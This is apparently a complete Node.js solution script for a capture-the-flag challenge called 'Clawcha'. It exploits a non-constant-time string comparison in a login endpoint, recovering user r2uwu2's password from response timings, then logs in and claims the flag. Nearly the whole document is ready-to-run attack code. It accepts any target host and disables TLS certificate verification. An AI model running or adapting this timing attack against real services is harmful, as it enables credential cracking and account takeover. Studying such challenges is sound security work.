#!/usr/bin/env node
/**
 * Clawcha CTF Timing Attack Solution
 *
 * This exploits a timing side-channel in JavaScript's !== operator.
 * String comparison is not constant-time - it stops at the first non-matching character.
 *
 * The r2uwu2 user's password equals the SECRET used for cookie signing.
 * By measuring login response times, we can crack the password character by character.
 */

const http = require('http');
const https = require('https');

// Configuration
const TARGET_HOST = process.argv[2] || 'localhost';
const TARGET_PORT = parseInt(process.argv[3]) || 8765;
const USE_HTTPS = process.argv[4] === 'https';

const SAMPLES_PER_CHAR = 200;  // Increase for noisy networks
const ROUNDS = 10;              // Multiple rounds reduce noise
const HEX_CHARS = '0123456789abcdef';

const httpModule = USE_HTTPS ? https : http;

async function measureLogin(username, password) {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify({ username, password });
    const start = process.hrtime.bigint();

    const options = {
      hostname: TARGET_HOST,
      port: TARGET_PORT,
      path: '/login',
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(data)
      },
      rejectUnauthorized: false
    };

    const req = httpModule.request(options, (res) => {
      let body = '';
      res.on('data', chunk => body += chunk);
      res.on('end', () => {
        const end = process.hrtime.bigint();
        try {
          resolve({
            time: Number(end - start),
            response: JSON.parse(body)
          });
        } catch (e) {
          resolve({ time: Number(end - start), response: { err: body } });
        }
      });
    });

    req.on('error', reject);
    req.write(data);
    req.end();
  });
}

async function verifyPassword(password) {
  const result = await measureLogin('r2uwu2', password);
  return result.response.success === true;
}

async function getFlag(cookie) {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify({ item: 'flag' });

    const options = {
      hostname: TARGET_HOST,
      port: TARGET_PORT,
      path: '/claw',
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(data),
        'Cookie': cookie
      },
      rejectUnauthorized: false
    };

    const req = httpModule.request(options, (res) => {
      let body = '';
      res.on('data', chunk => body += chunk);
      res.on('end', () => {
        try {
          resolve(JSON.parse(body));
        } catch (e) {
          resolve({ err: body });
        }
      });
    });

    req.on('error', reject);
    req.write(data);
    req.end();
  });
}

async function loginAndGetCookie(username, password) {
  return new Promise((resolve, reject) => {
    const data = JSON.stringify({ username, password });

    const options = {
      hostname: TARGET_HOST,
      port: TARGET_PORT,
      path: '/login',
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
        'Content-Length': Buffer.byteLength(data)
      },
      rejectUnauthorized: false
    };

    const req = httpModule.request(options, (res) => {
      let body = '';
      const cookies = res.headers['set-cookie'] || [];
      res.on('data', chunk => body += chunk);
      res.on('end', () => {
        resolve({
          response: JSON.parse(body),
          cookie: cookies.join('; ')
        });
      });
    });

    req.on('error', reject);
    req.write(data);
    req.end();
  });
}

async function crackPassword() {
  let known = '';

  console.log('[*] Starting timing attack on password...');
  console.log(`[*] Target: ${TARGET_HOST}:${TARGET_PORT}`);
  console.log(`[*] Samples per char: ${SAMPLES_PER_CHAR}, Rounds: ${ROUNDS}`);
  console.log('');

  // Warm up connections
  console.log('[*] Warming up...');
  for (let i = 0; i < 20; i++) {
    await measureLogin('r2uwu2', 'x'.repeat(32));
  }

  for (let pos = 0; pos < 32; pos++) {
    process.stdout.write(`[*] Cracking position ${pos}... `);

    const measurements = {};
    for (const char of HEX_CHARS) {
      measurements[char] = [];
    }

    // Collect samples in multiple rounds to reduce ordering effects
    for (let round = 0; round < ROUNDS; round++) {
      // Randomize character order each round
      const shuffled = HEX_CHARS.split('').sort(() => Math.random() - 0.5);

      for (const char of shuffled) {
        const samplesPerRound = Math.ceil(SAMPLES_PER_CHAR / ROUNDS);
        for (let sample = 0; sample < samplesPerRound; sample++) {
          const password = known + char + '0'.repeat(31 - pos);
          const result = await measureLogin('r2uwu2', password);
          measurements[char].push(result.time);
        }
      }
    }

    // Calculate trimmed mean (remove outliers)
    const trimmedMeans = {};
    for (const char of HEX_CHARS) {
      const sorted = [...measurements[char]].sort((a, b) => a - b);
      // Remove top and bottom 10%
      const trimStart = Math.floor(sorted.length * 0.1);
      const trimEnd = Math.floor(sorted.length * 0.9);
      const trimmed = sorted.slice(trimStart, trimEnd);
      const sum = trimmed.reduce((a, b) => a + b, 0);
      trimmedMeans[char] = sum / trimmed.length;
    }

    // Find the character with highest mean (slowest = more chars matched)
    const sorted = Object.entries(trimmedMeans).sort((a, b) => b[1] - a[1]);
    const bestChar = sorted[0][0];
    const secondBest = sorted[1][0];
    const timeDiff = (sorted[0][1] - sorted[1][1]) / 1e6;

    known += bestChar;

    console.log(`${bestChar} (delta: ${timeDiff.toFixed(3)}ms)`);
    console.log(`    Progress: ${known}${'?'.repeat(32 - known.length)}`);

    // Periodically verify we're on the right track
    if (pos === 7 || pos === 15 || pos === 23) {
      console.log('[*] Verification check...');
      // Try current guess plus common patterns
      const testPassword = known + '0'.repeat(32 - known.length);
      const verified = await verifyPassword(testPassword);
      if (verified) {
        console.log(`[+] Found password early: ${testPassword}`);
        return testPassword;
      }
    }
  }

  // Verify final password
  if (await verifyPassword(known)) {
    return known;
  }

  // Try variations if main guess failed (sometimes last char is wrong)
  console.log('[!] Main guess failed, trying variations...');
  for (const lastChar of HEX_CHARS) {
    const testPassword = known.slice(0, -1) + lastChar;
    if (await verifyPassword(testPassword)) {
      return testPassword;
    }
  }

  return null;
}

async function main() {
  console.log('=== Clawcha Timing Attack Exploit ===');
  console.log('');

  try {
    // Check if target is reachable
    const test = await measureLogin('test', 'test');
    if (test.response.err && test.response.err.includes('username')) {
      console.log('[!] Got unexpected error, server may not be running');
      return;
    }
    console.log('[+] Target is reachable');
    console.log('');

    // Crack the password
    const password = await crackPassword();

    if (!password) {
      console.log('[-] Failed to crack password');
      console.log('[!] Try increasing SAMPLES_PER_CHAR and ROUNDS');
      return;
    }

    console.log('');
    console.log(`[+] Password cracked: ${password}`);
    console.log('');

    // Login as r2uwu2
    console.log('[*] Logging in as r2uwu2...');
    const loginResult = await loginAndGetCookie('r2uwu2', password);

    if (!loginResult.response.success) {
      console.log(`[-] Login failed: ${JSON.stringify(loginResult.response)}`);
      return;
    }

    console.log(`[+] Login successful`);
    console.log(`[*] Cookie: ${loginResult.cookie}`);
    console.log('');

    // Get the flag
    console.log('[*] Claiming flag...');
    const flagResult = await getFlag(loginResult.cookie);

    if (flagResult.success) {
      console.log('');
      console.log('='.repeat(50));
      console.log(`[+] FLAG: ${flagResult.msg}`);
      console.log('='.repeat(50));
    } else {
      console.log(`[-] Failed to get flag: ${JSON.stringify(flagResult)}`);
    }

  } catch (err) {
    console.error('[-] Error:', err.message);
  }
}

main();
